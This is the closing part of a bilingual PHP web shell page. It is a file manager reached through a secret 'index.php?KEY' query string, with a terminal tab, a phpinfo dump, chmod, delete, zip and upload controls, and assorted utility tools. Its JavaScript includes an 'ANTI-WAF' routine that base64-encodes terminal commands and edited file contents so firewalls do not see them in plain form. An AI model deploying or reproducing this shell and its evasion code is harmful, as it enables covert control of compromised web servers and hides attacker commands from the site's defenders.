            <button type="submit" name="save_access_key" value="1" class="btn btn-v"><i class="fa-solid fa-floppy-disk"></i> <?=$t['save']?></button>
          </div>
        </form>
        <div style="font-size:.7rem;color:var(--mute)">
          <i class="fa-solid fa-triangle-exclamation" style="color:var(--y)"></i>
          <?=$lang==='id'
            ? 'Setelah disimpan, akses jadi <code>index.php?KUNCI</code>. Catat dulu — kalau lupa, edit $valid_hash manual di file.'
            : 'After saving, access becomes <code>index.php?KEY</code>. Write it down — if you forget it, edit $valid_hash manually in the file.'?>
        </div>
      </div>
    </div>
  </div>

</div><!-- /tab-tools -->

</div><!-- /wrap -->

<?php
// phpinfo output
if(isset($_GET['phpinfo'])){
    phpinfo();
    exit;
}
?>

<!-- MODALS -->
<div class="modal-overlay" id="permModal">
  <div class="modal">
    <div class="modal-title"><i class="fa-solid fa-lock"></i> <?=$t['perm_title']?></div>
    <form method="post" action="?dir=<?=$eDir?>&tab=files<?=$lp?>">
      <div class="modal-body">
        <div style="font-size:.8rem;color:var(--dim)"><?=$t['perm_file']?>: <span id="permFileNameDisplay" style="color:var(--txt);font-weight:600;font-family:'Fira Code',monospace"></span></div>
        <input type="hidden" name="perm_file" id="permFileName">
        <div class="input-group"><label><?=$t['perm_mode']?></label><input type="text" name="permissions" id="permValue" class="field-sm" placeholder="755" maxlength="4" style="flex:none;width:90px"></div>
        <div style="display:flex;gap:5px;flex-wrap:wrap">
          <?php foreach(['755'=>'755','644'=>'644','777'=>'777','600'=>'600','400'=>'400'] as $v=>$l):?>
          <button type="button" class="btn btn-ghost" style="font-size:.7rem;padding:4px 10px" onclick="document.getElementById('permValue').value='<?=$v?>'"><?=$l?></button>
          <?php endforeach;?>
        </div>
      </div>
      <div class="modal-footer">
        <button type="submit" name="change_perms" class="btn btn-v"><i class="fa-solid fa-check"></i> <?=$t['apply']?></button>
        <button type="button" class="btn btn-ghost" onclick="closeModal('permModal')"><?=$t['cancel']?></button>
      </div>
    </form>
  </div>
</div>

<div class="modal-overlay" id="copyMoveModal">
  <div class="modal">
    <div class="modal-title"><i class="fa-solid fa-arrows-up-down-left-right"></i> <?=$t['cm_title']?></div>
    <div class="modal-body">
      <div style="font-size:.8rem;color:var(--dim)"><?=$t['cm_file']?>: <span id="cmFileName" style="color:var(--txt);font-weight:600;font-family:'Fira Code',monospace"></span></div>
      <form method="post" action="?dir=<?=$eDir?>&tab=files<?=$lp?>" id="copyForm">
        <input type="hidden" name="copy_src" id="copySrc">
        <div style="display:flex;gap:7px;align-items:center;margin-top:7px">
          <label style="font-size:.72rem;color:var(--dim);min-width:75px"><?=$t['cm_dest']?></label>
          <input type="text" name="copy_dest" class="field-sm" placeholder="<?=htmlspecialchars((string)$root_dir)?>" style="flex:1">
        </div>
        <div style="margin-top:10px;display:flex;justify-content:flex-end"><button type="submit" name="copy_file" class="btn btn-c"><i class="fa-solid fa-copy"></i> <?=$t['copy_here']?></button></div>
      </form>
      <hr style="border-color:var(--b1);margin:9px 0">
      <form method="post" action="?dir=<?=$eDir?>&tab=files<?=$lp?>" id="moveForm">
        <input type="hidden" name="move_src" id="moveSrc">
        <div style="display:flex;gap:7px;align-items:center">
          <label style="font-size:.72rem;color:var(--dim);min-width:75px"><?=$t['cm_dest']?></label>
          <input type="text" name="move_dest" class="field-sm" placeholder="<?=htmlspecialchars((string)$root_dir)?>" style="flex:1">
        </div>
        <div style="margin-top:10px;display:flex;gap:7px;justify-content:flex-end">
          <button type="submit" name="move_file" class="btn btn-v"><i class="fa-solid fa-truck-fast"></i> <?=$t['move_here']?></button>
          <button type="button" class="btn btn-ghost" onclick="closeModal('copyMoveModal')"><?=$t['cancel']?></button>
        </div>
      </form>
    </div>
  </div>
</div>

<!-- FIX: Extract modal - action menggunakan dir yang benar -->
<div class="modal-overlay" id="extractModal">
  <div class="modal">
    <div class="modal-title"><i class="fa-solid fa-box-archive"></i> <?=$t['extract_zip']?></div>
    <form method="post" action="?dir=<?=$eDir?>&tab=files<?=$lp?>">
      <input type="hidden" name="zip_file" id="extractZipFile">
      <div class="modal-body">
        <div style="font-size:.8rem;color:var(--dim)"><?=$lang==='id'?'File ZIP':'ZIP File'?>: <span id="extractZipName" style="color:var(--v3);font-family:'Fira Code',monospace;font-weight:600"></span></div>
        <div style="font-size:.76rem;color:var(--dim);background:var(--s3);padding:9px 13px;border-radius:var(--rads);border:1px solid var(--b1);">
          <i class="fa-solid fa-circle-info" style="color:var(--v2)"></i>
          <?=$lang==='id'?'Akan diekstrak ke folder dengan nama yang sama di direktori ini.':'Will be extracted to a same-named folder in this directory.'?>
        </div>
        <div style="font-size:.72rem;color:var(--mute)"><i class="fa-solid fa-folder"></i> <?=$lang==='id'?'Direktori target:':'Target directory:'?> <code style="color:var(--c2)"><?=htmlspecialchars($current_dir)?></code></div>
      </div>
      <div class="modal-footer">
        <button type="submit" name="extract_zip" class="btn btn-v"><i class="fa-solid fa-box-archive"></i> <?=$t['extract']?></button>
        <button type="button" class="btn btn-ghost" onclick="closeModal('extractModal')"><?=$t['cancel']?></button>
      </div>
    </form>
  </div>
</div>

<div class="modal-overlay" id="bulkZipModal">
  <div class="modal">
    <div class="modal-title"><i class="fa-solid fa-file-zipper"></i> <?=$t['bulk_zip_title']?></div>
    <form method="post" action="?dir=<?=$eDir?>&tab=zip<?=$lp?>">
      <div class="modal-body">
        <div style="display:flex;gap:7px;align-items:center">
          <label style="font-size:.72rem;color:var(--dim);min-width:75px"><?=$t['bulk_zip_name']?></label>
          <input type="text" name="zip_name" class="field-sm" placeholder="archive.zip" style="flex:1">
        </div>
        <div id="bulkZipFiles" style="font-size:.75rem;color:var(--dim);max-height:150px;overflow-y:auto;padding:7px;background:var(--bg);border:1px solid var(--b2);border-radius:var(--rads)"></div>
      </div>
      <div class="modal-footer">
        <button type="submit" name="create_zip" class="btn btn-v"><i class="fa-solid fa-file-zipper"></i> <?=$t['make_zip']?></button>
        <button type="button" class="btn btn-ghost" onclick="closeModal('bulkZipModal')"><?=$t['cancel']?></button>
      </div>
    </form>
  </div>
</div>

<div class="confirm-modal-overlay" id="confirmModal">
  <div class="confirm-box">
    <div class="confirm-icon-wrap del"><i class="fa-solid fa-trash-can"></i></div>
    <div class="confirm-title" id="confirmTitle"><?=$lang==='id'?'Konfirmasi Hapus':'Confirm Delete'?></div>
    <div class="confirm-msg" id="confirmMsg"><?=$lang==='id'?'Apakah Anda yakin ingin menghapus:':'Are you sure you want to delete:'?></div>
    <div class="confirm-file" id="confirmFile"></div>
    <div class="confirm-footer">
      <a id="confirmYesBtn" href="#" class="btn btn-r"><i class="fa-solid fa-trash"></i> <?=$lang==='id'?'Ya, Hapus':'Yes, Delete'?></a>
      <button class="btn btn-ghost" onclick="closeConfirm()"><i class="fa-solid fa-xmark"></i> <?=$t['cancel']?></button>
    </div>
  </div>
</div>

<div id="tc"></div>

<script>
const LANG = '<?=$lang?>';
const CURRENT_DIR = '<?=$js_current_dir?>';
const ROOT_DIR    = '<?=$js_root_dir?>';
const LP = '<?=addslashes($lp)?>';

const I18N = {
  bulkSelected: '<?=addslashes($t['bulk_selected'])?>',
  toastSuccess: '<?=addslashes($t['toast_success'])?>',
  toastError:   '<?=addslashes($t['toast_error'])?>',
  confirmTitle: LANG==='id' ? 'Konfirmasi Hapus' : 'Confirm Delete',
  confirmMsg:   LANG==='id' ? 'Apakah Anda yakin ingin menghapus:' : 'Are you sure you want to delete:',
  yesDelete:    LANG==='id' ? 'Ya, Hapus' : 'Yes, Delete',
  cancel:       LANG==='id' ? 'Batal' : 'Cancel',
};

// ── TOAST ──
(function(){
  const p=new URLSearchParams(location.search);
  const type=p.get('t_type'),msg=p.get('t_msg');
  if(!type||!msg)return;
  const np=new URLSearchParams(location.search);
  np.delete('t_type');np.delete('t_msg');
  history.replaceState(null,'','?'+np.toString());
  showToast(type,decodeURIComponent(msg));
})();

function showToast(type,msg,dur=5000){
  const isOk=type==='success';
  const el=document.createElement('div');
  el.className='toast '+(isOk?'toast-ok':'toast-err');
  el.style.setProperty('--dur',(dur/1000)+'s');
  el.innerHTML=`<div class="toast-stripe"></div><div class="toast-inner"><div class="toast-ico"><i class="fa-solid ${isOk?'fa-circle-check':'fa-circle-xmark'}"></i></div><div class="toast-content"><div class="toast-title">${isOk?I18N.toastSuccess:I18N.toastError}</div><div class="toast-msg">${msg}</div></div></div><button class="toast-x"><i class="fa-solid fa-xmark"></i></button><div class="tbar"></div>`;
  document.getElementById('tc').appendChild(el);
  let gone=false;
  function dismiss(){if(gone)return;gone=true;el.classList.add('hiding');el.addEventListener('animationend',()=>el.remove(),{once:true});}
  el.querySelector('.toast-x').addEventListener('click',e=>{e.stopPropagation();dismiss();});
  setTimeout(dismiss,dur);
}

// ── CONFIRM DELETE ──
function confirmDelete(type,name,url){
  document.getElementById('confirmTitle').textContent=I18N.confirmTitle;
  document.getElementById('confirmMsg').textContent=I18N.confirmMsg;
  document.getElementById('confirmFile').textContent=name;
  const btn=document.getElementById('confirmYesBtn');
  btn.href=url;btn.onclick=null;
  btn.innerHTML='<i class="fa-solid fa-trash"></i> '+I18N.yesDelete;
  document.getElementById('confirmModal').classList.add('active');
}
function closeConfirm(){document.getElementById('confirmModal').classList.remove('active');}
document.getElementById('confirmModal').addEventListener('click',function(e){if(e.target===this)closeConfirm();});

// ── TAB SWITCHING ──
const TAB_MAP={files:0,upload:1,create:2,zip:3,unzip:4,search:5,terminal:6,tools:7};

function switchTab(name){
  document.querySelectorAll('.tab-content').forEach(t=>t.classList.remove('active'));
  document.querySelectorAll('.tab').forEach(t=>t.classList.remove('active'));
  const content=document.getElementById('tab-'+name);
  if(content)content.classList.add('active');
  const idx=TAB_MAP[name]??0;
  const tabEls=document.querySelectorAll('.tab');
  if(tabEls[idx])tabEls[idx].classList.add('active');
  const url=new URL(location.href);
  url.searchParams.set('tab',name);
  if(name!=='files'){url.searchParams.delete('edit');url.searchParams.delete('rename');}
  history.replaceState({tab:name},'','?'+url.searchParams.toString());
  if(name==='terminal') setTimeout(()=>{document.getElementById('cmdInput')?.focus();},80);
}

window.addEventListener('popstate',function(e){
  if(e.state&&e.state.tab){
    document.querySelectorAll('.tab-content').forEach(t=>t.classList.remove('active'));
    document.querySelectorAll('.tab').forEach(t=>t.classList.remove('active'));
    const c=document.getElementById('tab-'+e.state.tab);
    if(c)c.classList.add('active');
    const idx=TAB_MAP[e.state.tab]??0;
    const tabBtns=document.querySelectorAll('.tab');
    if(tabBtns[idx])tabBtns[idx].classList.add('active');
  }
});

// ── FILE UPLOAD DROP ──
function handleFileChange(input){
  const drop=document.getElementById('fileDrop');
  const label=document.getElementById('fileName');
  if(input.files&&input.files.length>0){
    const names=Array.from(input.files).map(f=>f.name);
    label.textContent=names.length>1?names.length+' file: '+names.slice(0,3).join(', ')+(names.length>3?'…':''):names[0];
    drop.classList.add('has-file');
  }else{
    label.textContent=LANG==='id'?'Klik atau seret & lepas file di sini...':'Click or drag & drop files here...';
    drop.classList.remove('has-file');
  }
}
(function(){
  const drop=document.getElementById('fileDrop');
  if(!drop)return;
  ['dragenter','dragover'].forEach(ev=>drop.addEventListener(ev,e=>{e.preventDefault();drop.classList.add('drag-over');}));
  ['dragleave','dragend','drop'].forEach(ev=>drop.addEventListener(ev,()=>drop.classList.remove('drag-over')));
  drop.addEventListener('drop',e=>{e.preventDefault();const inp=document.getElementById('fileInput');if(e.dataTransfer.files.length){inp.files=e.dataTransfer.files;handleFileChange(inp);}});
})();

// ── BULK SELECT ──
function toggleSelectAll(cb){document.querySelectorAll('.row-cb:not(#selectAll)').forEach(c=>{c.checked=cb.checked;updateRowHighlight(c);});updateBulkBar();}
function updateRowHighlight(cb){const row=cb.closest('tr');if(row)row.classList.toggle('selected',cb.checked);}
function updateBulkBar(){
  const checked=document.querySelectorAll('.row-cb:not(#selectAll):checked');
  document.getElementById('bulkCount').textContent=checked.length+' '+I18N.bulkSelected;
  document.getElementById('bulkBar').classList.toggle('active',checked.length>0);
}
document.addEventListener('change',function(e){if(e.target.classList.contains('row-cb')&&e.target.id!=='selectAll'){updateRowHighlight(e.target);updateBulkBar();}});
function getSelectedFiles(){return Array.from(document.querySelectorAll('.row-cb:not(#selectAll):checked')).map(c=>c.value);}
function clearSelection(){document.querySelectorAll('.row-cb').forEach(c=>{c.checked=false;});document.querySelectorAll('tr.selected').forEach(r=>r.classList.remove('selected'));document.getElementById('selectAll').checked=false;updateBulkBar();}
function bulkDelete(){const files=getSelectedFiles();if(!files.length){showToast('error',LANG==='id'?'Pilih minimal satu file':'Select at least one file');return;}confirmBulkDelete(files);}
function confirmBulkDelete(files){
  document.getElementById('confirmTitle').textContent=I18N.confirmTitle;
  document.getElementById('confirmMsg').textContent=LANG==='id'?'Hapus '+files.length+' item?':'Delete '+files.length+' items?';
  document.getElementById('confirmFile').textContent=files.slice(0,3).join(', ')+(files.length>3?'…':'');
  const btn=document.getElementById('confirmYesBtn');
  btn.href='#';
  btn.onclick=function(e){
    e.preventDefault();closeConfirm();
    const eDir=encodeURIComponent(CURRENT_DIR);
    let done=0;
    files.forEach(f=>{fetch('?dir='+eDir+'&delete='+encodeURIComponent(f)+LP).then(()=>{done++;if(done===files.length)location.reload();}).catch(()=>{done++;if(done===files.length)location.reload();});});
  };
  document.getElementById('confirmModal').classList.add('active');
}
function openBulkZipModal(){
  const files=getSelectedFiles();
  if(!files.length){showToast('error',LANG==='id'?'Pilih minimal satu file':'Select at least one file');return;}
  const cont=document.getElementById('bulkZipFiles');
  cont.innerHTML=files.map(f=>`<input type="hidden" name="zip_files[]" value="${f.replace(/"/g,'&quot;')}"><div style="padding:2px 0;display:flex;align-items:center;gap:5px"><i class="fa-solid fa-file" style="color:var(--v2);font-size:.75rem"></i><span style="font-size:.76rem">${f}</span></div>`).join('');
  openModal('bulkZipModal');
}

// ── MODALS ──
function openModal(id){document.getElementById(id).classList.add('active');}
function closeModal(id){document.getElementById(id).classList.remove('active');}
document.querySelectorAll('.modal-overlay').forEach(m=>{m.addEventListener('click',e=>{if(e.target===m)m.classList.remove('active');});});
function openPermModal(name,perms){document.getElementById('permFileName').value=name;document.getElementById('permFileNameDisplay').textContent=name;document.getElementById('permValue').value=perms;openModal('permModal');}
function openCopyMoveModal(name){document.getElementById('cmFileName').textContent=name;document.getElementById('copySrc').value=name;document.getElementById('moveSrc').value=name;openModal('copyMoveModal');}
function openExtractModal(name){document.getElementById('extractZipFile').value=name;document.getElementById('extractZipName').textContent=name;openModal('extractModal');}

// ── EDITOR ──
function editorTab(e){
  if(e.key==='Tab'){e.preventDefault();const ta=e.target,s=ta.selectionStart,end=ta.selectionEnd;ta.value=ta.value.substring(0,s)+'    '+ta.value.substring(end);ta.selectionStart=ta.selectionEnd=s+4;}
  if((e.ctrlKey||e.metaKey)&&e.key==='s'){e.preventDefault();document.getElementById('editorForm')?.submit();}
}

// ── SERVER CLOCK ──
(function(){
  const el=document.getElementById('server-clock');
  if(!el)return;
  let now=new Date('<?=date('Y-m-d\TH:i:s')?>');
  setInterval(()=>{
    now=new Date(now.getTime()+1000);
    const locale=LANG==='id'?'id-ID':'en-GB';
    el.textContent=now.toLocaleDateString(locale,{day:'2-digit',month:'short',year:'numeric'})+' '+now.toLocaleTimeString(locale);
  },1000);
})();

// ── TOOL PANEL TOGGLE ──
function toggleToolPanel(id){
  const panels=document.querySelectorAll('.tool-panel');
  panels.forEach(p=>{
    if(p.id===id) p.classList.toggle('active');
    else p.classList.remove('active');
  });
  // Scroll to panel
  const target=document.getElementById(id);
  if(target&&target.classList.contains('active')){
    setTimeout(()=>target.scrollIntoView({behavior:'smooth',block:'nearest'}),50);
  }
}

// ── COPY TEXT ──
function copyText(id){
  const el=document.getElementById(id);
  if(!el)return;
  const txt=el.tagName==='TEXTAREA'||el.tagName==='INPUT'?el.value:el.textContent;
  navigator.clipboard.writeText(txt).then(()=>showToast('success',LANG==='id'?'Tersalin ke clipboard!':'Copied to clipboard!')).catch(()=>{});
}

// ── HASH GENERATOR ──
async function doHash(){
  const txt=document.getElementById('hashInput').value;
  if(!txt){showToast('error','Input cannot be empty');return;}
  const fd=new FormData();
  fd.append('tool_hash','1');
  fd.append('hash_input',txt);
  const r=await fetch(location.href,{method:'POST',body:fd});
  const d=await r.json();
  document.getElementById('hashResult').style.display='flex';
  for(const k of['md5','sha1','sha256','sha512']){
    const el=document.getElementById('hash-'+k);
    if(el&&d[k]) el.textContent=d[k];
  }
}

// ── BASE64 ──
function doB64(mode){
  const inp=document.getElementById('b64Input').value;
  const out=document.getElementById('b64Output');
  if(!inp){out.textContent='—';return;}
  try{
    if(mode==='enc') out.textContent=btoa(unescape(encodeURIComponent(inp)));
    else out.textContent=decodeURIComponent(escape(atob(inp)));
  }catch(e){out.textContent='Error: '+e.message;}
}

// ── JSON FORMATTER ──
function doJson(mode){
  const inp=document.getElementById('jsonInput').value;
  const out=document.getElementById('jsonOutput');
  const status=document.getElementById('jsonStatus');
  try{
    const parsed=JSON.parse(inp);
    if(mode==='format'){
      out.textContent=JSON.stringify(parsed,null,2);
      status.innerHTML='<span style="color:var(--g)"><i class="fa-solid fa-check-circle"></i> Valid JSON</span>';
    } else {
      out.textContent=JSON.stringify(parsed);
      status.innerHTML='<span style="color:var(--g)"><i class="fa-solid fa-check-circle"></i> Valid JSON (minified)</span>';
    }
  }catch(e){
    out.textContent='Parse error: '+e.message;
    status.innerHTML='<span style="color:var(--r)"><i class="fa-solid fa-circle-xmark"></i> Invalid JSON</span>';
  }
}

// ── REGEX TESTER ──
async function doRegex(){
  const pattern=document.getElementById('regexPattern').value;
  const subject=document.getElementById('regexSubject').value;
  const out=document.getElementById('regexResult');
  if(!pattern){out.textContent='Enter a pattern';return;}
  const fd=new FormData();
  fd.append('tool_regex','1');
  fd.append('regex_pattern',pattern);
  fd.append('regex_subject',subject);
  try{
    const r=await fetch(location.href,{method:'POST',body:fd});
    const d=await r.json();
    if(d.error){out.textContent='Error: '+d.error;return;}
    if(d.count===0){
      out.textContent='<?=addslashes($t['no_match'])?>';
    } else {
      out.textContent=d.count+' <?=addslashes($t['matches'])?>:\n'+d.matches.join('\n');
    }
  }catch(e){out.textContent='Request error: '+e.message;}
}

// ── HTPASSWD ──
async function doHtpasswd(){
  const user=document.getElementById('htUser').value;
  const pass=document.getElementById('htPass').value;
  const out=document.getElementById('htResult');
  if(!user||!pass){showToast('error',LANG==='id'?'Username dan password harus diisi':'Username and password required');return;}
  const fd=new FormData();
  fd.append('tool_htpasswd','1');
  fd.append('ht_user',user);
  fd.append('ht_pass',pass);
  try{
    const r=await fetch(location.href,{method:'POST',body:fd});
    const d=await r.json();
    if(d.error){out.textContent='Error: '+d.error;return;}
    out.textContent=d.line;
    showToast('success',LANG==='id'?'Hash berhasil digenerate':'Hash generated successfully');
  }catch(e){out.textContent='Error: '+e.message;}
}
function toggleHtPass(){
  const inp=document.getElementById('htPass');
  const icon=document.getElementById('htEyeIcon');
  if(inp.type==='password'){inp.type='text';icon.className='fa-solid fa-eye-slash';}
  else{inp.type='password';icon.className='fa-solid fa-eye';}
}

// ── IMAGE CONVERTER ──
async function doImgConv(e){
  e.preventDefault();
  const file=document.getElementById('imgFile').files[0];
  if(!file){showToast('error','Select an image first');return;}
  const fd=new FormData();
  fd.append('tool_imgconv','1');
  fd.append('img_file',file);
  fd.append('img_fmt',document.getElementById('imgFmt').value);
  fd.append('img_q',document.getElementById('imgQuality').value);
  fd.append('img_w',document.getElementById('imgW').value||'0');
  fd.append('img_h',document.getElementById('imgH').value||'0');
  try{
    const r=await fetch(location.href,{method:'POST',body:fd});
    const d=await r.json();
    if(d.error){showToast('error',d.error);return;}
    const src='data:'+d.mime+';base64,'+d.base64;
    document.getElementById('imgConvPreview').src=src;
    document.getElementById('imgConvInfo').textContent=d.w+'×'+d.h+' px · '+d.mime;
    const dl=document.getElementById('imgConvDownload');
    dl.href=src;
    dl.download='converted.'+document.getElementById('imgFmt').value;
    document.getElementById('imgConvResult').style.display='block';
    showToast('success',LANG==='id'?'Konversi berhasil':'Conversion successful');
  }catch(e){showToast('error','Error: '+e.message);}
}

// ── CHMOD CALC ──
function calcChmod(){
  let oct='';
  for(const grp of['o','g','t']){
    let val=0;
    document.querySelectorAll(`.chmod-cb[data-grp="${grp}"]`).forEach(cb=>{if(cb.checked)val+=parseInt(cb.dataset.val);});
    oct+=val;
  }
  document.getElementById('chmodResult').textContent=oct;
}
function setChmod(oct){
  const vals=oct.split('').map(Number);
  const grps=['o','g','t'];
  grps.forEach((grp,gi)=>{
    const v=vals[gi];
    document.querySelectorAll(`.chmod-cb[data-grp="${grp}"]`).forEach(cb=>{
      cb.checked=!!(v&parseInt(cb.dataset.val));
    });
  });
  document.getElementById('chmodResult').textContent=oct;
}

// ── CRON BUILDER ──
function buildCron(){
  const fields=['minute','hour','day_month','month','day_week'];
  const parts=fields.map(f=>(document.getElementById('cron-'+f)?.value||'*').trim()||'*');
  const expr=parts.join(' ');
  document.getElementById('cronOutput').textContent=expr;
  describeCron(parts);
}
function setCron(expr){
  const parts=expr.split(' ');
  const fields=['minute','hour','day_month','month','day_week'];
  fields.forEach((f,i)=>{const el=document.getElementById('cron-'+f);if(el)el.value=parts[i]||'*';});
  document.getElementById('cronOutput').textContent=expr;
  describeCron(parts);
}
function describeCron(parts){
  const el=document.getElementById('cronDesc');
  if(!el)return;
  const [min,hr,dom,mon,dow]=parts;
  let desc=[];
  if(min==='*')desc.push(LANG==='id'?'setiap menit':'every minute');
  else if(min.startsWith('*/'))desc.push((LANG==='id'?'setiap ':'every ')+min.slice(2)+(LANG==='id'?' menit':' minutes'));
  else desc.push((LANG==='id'?'menit ke-':'at minute ')+min);
  if(hr!=='*'){
    if(hr.startsWith('*/'))desc.push((LANG==='id'?'setiap ':'every ')+hr.slice(2)+(LANG==='id'?' jam':' hours'));
    else if(hr.includes('-')){const [a,b]=hr.split('-');desc.push((LANG==='id'?'jam ':'hour ')+a+'-'+b);}
    else desc.push((LANG==='id'?'jam ':'at hour ')+hr);
  }
  if(dom!=='*') desc.push((LANG==='id'?'tanggal ':'on day ')+dom);
  if(mon!=='*'){const months=['','Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];desc.push((LANG==='id'?'bulan ':'in ')+( months[parseInt(mon)]||mon));}
  if(dow!=='*'){const days=['Sun','Mon','Tue','Wed','Thu','Fri','Sat'];desc.push((LANG==='id'?'hari ':'on ')+(days[parseInt(dow)]||dow));}
  el.textContent=desc.join(', ');
}

// ── UUID GENERATOR ──
async function doUUID(){
  const count=parseInt(document.getElementById('uuidCount').value)||1;
  const fd=new FormData();
  fd.append('tool_uuid','1');
  fd.append('uuid_count',Math.min(Math.max(count,1),20));
  try{
    const resp=await fetch(window.location.href,{method:'POST',body:fd});
    const d=await resp.json();
    const el=document.getElementById('uuidResult');
    if(d.uuids) el.textContent=d.uuids.join('\n');
  }catch(e){alert(e.message);}
}

// ── URL ENCODER/DECODER ──
async function doUrlEnc(op){
  const txt=document.getElementById('urlencInput').value;
  const fd=new FormData();
  fd.append('tool_urlenc','1');
  fd.append('urlenc_op',op);
  fd.append('urlenc_text',txt);
  try{
    const resp=await fetch(window.location.href,{method:'POST',body:fd});
    const d=await resp.json();
    document.getElementById('urlencResult').textContent=d.result||'—';
  }catch(e){alert(e.message);}
}

// ── TEXT STATISTICS ──
async function doTextStats(){
  const txt=document.getElementById('statsInput').value;
  const fd=new FormData();
  fd.append('tool_textstats','1');
  fd.append('stats_text',txt);
  try{
    const resp=await fetch(window.location.href,{method:'POST',body:fd});
    const d=await resp.json();
    document.getElementById('stat-chars').textContent=d.chars||0;
    document.getElementById('stat-charsnospace').textContent=d.charsnospace||0;
    document.getElementById('stat-words').textContent=d.words||0;
    document.getElementById('stat-lines').textContent=d.lines||0;
    document.getElementById('stat-sentences').textContent=d.sentences||0;
  }catch(e){console.error(e);}
}

// ── PASSWORD GENERATOR ──
async function doPassGen(){
  const len=parseInt(document.getElementById('passLen').value)||16;
  const special=document.getElementById('passSpecial').checked;
  const fd=new FormData();
  fd.append('tool_passgen','1');
  fd.append('pass_len',len);
  if(special) fd.append('pass_special','1');
  try{
    const resp=await fetch(window.location.href,{method:'POST',body:fd});
    const d=await resp.json();
    document.getElementById('passResult').textContent=d.password||'—';
  }catch(e){alert(e.message);}
}

// ── TIMESTAMP CONVERTER ──
async function doTimestamp(){
  const val=document.getElementById('tsInput').value;
  const op=document.querySelector('input[name="tsOp"]:checked').value;
  const fd=new FormData();
  fd.append('tool_timestamp','1');
  fd.append('ts_op',op);
  fd.append('ts_val',val);
  try{
    const resp=await fetch(window.location.href,{method:'POST',body:fd});
    const d=await resp.json();
    document.getElementById('tsResult').textContent=d.result||'—';
  }catch(e){alert(e.message);}
}

function updateTsOp(){
  document.getElementById('tsInput').placeholder=document.querySelector('input[name="tsOp"]:checked').value==='todate'?'1734891600':'2025-04-22 15:30:00';
}

// ── ZIP UPLOAD DROP ──
function handleZipChange(input){
  const drop=document.getElementById('zipDrop');
  const label=document.getElementById('zipName');
  if(!drop||!label)return;
  if(input.files&&input.files.length>0){
    label.textContent=input.files[0].name;
    drop.classList.add('has-file');
  }else{
    drop.classList.remove('has-file');
  }
}
(function(){
  const drop=document.getElementById('zipDrop');
  if(!drop)return;
  const inp=drop.querySelector('input[type=file]');
  ['dragenter','dragover'].forEach(ev=>drop.addEventListener(ev,e=>{e.preventDefault();drop.classList.add('drag-over');}));
  ['dragleave','dragend','drop'].forEach(ev=>drop.addEventListener(ev,()=>drop.classList.remove('drag-over')));
  drop.addEventListener('drop',e=>{
    e.preventDefault();
    if(e.dataTransfer&&e.dataTransfer.files&&e.dataTransfer.files.length&&inp){inp.files=e.dataTransfer.files;handleZipChange(inp);}
  });
})();

// ── ANTI-WAF: payload dikirim base64 (UTF-8 safe) ──
function b64enc(str){
  try{
    const bytes=new TextEncoder().encode(str);
    let bin='';
    for(let i=0;i<bytes.length;i++) bin+=String.fromCharCode(bytes[i]);
    return btoa(bin);
  }catch(e){ return ''; }
}
function termSubmit(form){
  const inp=document.getElementById('cmdInput');
  const hp=document.getElementById('cmdPayload');
  if(!inp||!hp) return true;
  const val=inp.value||'';
  if(val.trim()===''){ hp.value=''; return true; }
  hp.value='b64:'+b64enc(val);
  inp.value='';          // command tidak terkirim plain
  return true;
}
function editorSubmit(form){
  const ta=document.getElementById('editorArea');
  const hp=document.getElementById('editorPayload');
  if(!ta||!hp) return true;
  if(ta.value.length>524288) return true;   // >512KB → kirim apa adanya (hindari post_max_size)
  hp.value='b64:'+b64enc(ta.value);
  ta.value='';
  ta.disabled=true;
  return true;
}

document.addEventListener('DOMContentLoaded',()=>{buildCron();calcChmod();});
</script>
</body>
</html>
